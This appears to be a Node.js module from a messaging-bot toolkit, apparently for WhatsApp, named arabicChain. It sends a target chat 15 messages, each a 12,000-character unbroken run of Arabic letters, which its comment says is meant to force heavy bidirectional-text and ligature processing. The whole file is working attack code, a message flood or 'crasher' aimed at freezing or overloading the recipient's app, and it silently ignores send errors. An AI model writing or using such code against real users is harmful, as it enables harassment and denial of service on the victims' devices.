// arabicChain - long no-space RTL run, forces bidi + ligature resolution
module.exports = async function arabicChain(sock, jid, n = 15) {
  let sent = 0;
  for (let i = 0; i < n; i++) {
    let s = ''; for (let k = 0; k < 12000; k++) s += String.fromCharCode(0x0627 + (k % 28));
    try { await sock.sendMessage(jid, { text: s }); sent++; } catch {}
  }
  return { sent };
};
